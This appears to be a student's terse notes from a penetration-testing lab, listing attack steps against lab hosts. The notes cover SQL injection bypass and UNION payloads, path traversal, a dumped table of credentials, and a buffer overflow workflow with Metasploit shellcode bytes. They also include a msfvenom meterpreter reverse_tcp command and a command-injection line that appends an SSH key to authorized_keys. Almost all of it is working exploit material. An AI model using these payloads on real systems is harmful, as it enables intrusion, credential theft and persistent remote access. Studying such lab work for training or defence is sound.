```
lin-ops: RHDU-503-M qYL2uTC1X3qJMlq 10.50.26.45 http://10.50.20.250:8000
greybox: RHDU-503-M qYL2uTC1X3qJMlq 10.50.38.68

ping sweep: for i in {1..254};do (ping -c 1 <IP>.$i 2>/dev/null | grep "bytes from" &);done

nmap -v -sT -Pn -T4 --script discovery 192.168.28.100

ssh student@10.50.38.68 -L 4444:192.168.28.111:8080



../../../../../../../../../../../etc/passwd



?username=tom' or 1='1&passwd=tom' or 1='1


http://10.50.40.232/uniondemo.php?Selection=3 UNION select table_schema, table_name, table_column FROM information_schema.columns


http://localhost:10034/cases/productsCategory.php?category=1 UNION select username,password,email FROM sqlinjection.members




Boss | 6jr9E3hTQAMpUFKPC19M | admin@website.com
-- | -- | --
Maverick | turn&burn | scientollogy4life@hotmail.com
phreak | pwd | incarcerated@yahoo.com
Susan | flowers99 | susan.boyle@eHarmony.com
TW | imAPlaya | tiger@woods.com
1-2-3-4 | sayULuvM3 | cmnshkyrbdy@baby.org
rich_kid | 1M$ | mark@fb.com
p0pStar | thrilla | MJ@neverland.edu
Joe | vato | smarttest@plnitErth.gov
  | flag: | 87s2V }

bVpsTXlaa0hwcFJoUDFzaFBYQXQK

firstname=Hacker&lastname=Boy&username=Boss3&password=password&email=admin%40website.com&parmission=1&submit=Register

xfreerdp /u:student /v:10.50.26.201 -dynamic-resolution +glyph-cache +clipboard

INSERT INTO members (first_name, last_name, username, password, email, permission) VALUES ('Hacker', 'Boy', 'hacker', 'hacker', 'hacker', 1)




gdp <function>

disass

disass <function>

run

aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

https://wiremask.eu/tools/buffer-overflow-pattern-generator/

quit

vim lin_buf.py (wiremask string)

gdb func

run <<< $(python demo_attack.py)

put eip value in wiremask, get offset

script: string * 62

quit

env - gdb func

show env

unset env LINES/COLUMNS

show env

run func

aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa

info proc map

find /b <first after heap>, <bottom of stack>, 0xff, 0xe4

quit

script change eip to reverse value

mfsconsole

use payload/linux/x86/exec

show options

set CMD whoami

generate -b "\x00" -f python

copy: buf =  b""
      buf += b"\xdb\xca\xd9\x74\x24\xf4\xbe\x79\x03\xf7\x38\x58"
      buf += b"\x33\xc9\xb1\x0b\x31\x70\x19\x83\xe8\xfc\x03\x70"
      buf += b"\x15\x9b\xf6\x9d\x33\x03\x60\x33\x22\xdb\xbf\xd7"
      buf += b"\x23\xfc\xa8\x38\x47\x6a\x29\x2f\x88\x08\x40\xc1"
      buf += b"\x5f\x2f\xc0\xf5\x67\xaf\xe5\x05\x1f\xc7\x8a\x64"
      buf += b"\xb2\x7e\x55\x30\x1f\x09\xb4\x73\x1f"

add under eip

add + buf in print statement

sudo ./func <<< $(python lin_buf.py)



Windows:

msfvenom -p windows/meterpreter/reverse_tcp lhost=10.50.26.45 lport=4444 -b "\x00" -f python

www-data:x:33:33:www-data:/var/www:/bin/bash

; echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDPQXLFnZxl1JlSgGGtTwUUfMHvsVV20ISA1EZfA04OaX+k5EEifA83bBwsuaM/EkPFvLyi8jL3bmxGnNx/PxR7VXfprON+h3qoqmn9dJbGgwGwXSYmF+XC1Om2lZx2N61gOCtkb7mqq2BHo6b3WUB5yvPlCIWM31TwAzzJzLsW5DpIxUGaKt9o0h4ux/LRbayLQWVISRJp8TZUliKdSGyKe3mi1F9OKu7d7Huhh8suOoF14mdTygWy7iyD2AvHzzOrrmT0P9qNmKiJW7lYHVNkGjc+Jagg0wtLqMVRXiVtOIZ7VNrqCAYWQ1p9mlOXBhb2GYXhQ2OKfVdHaNj5jrvz student@lin-ops" >> /var/www/.ssh/authorized_keys
```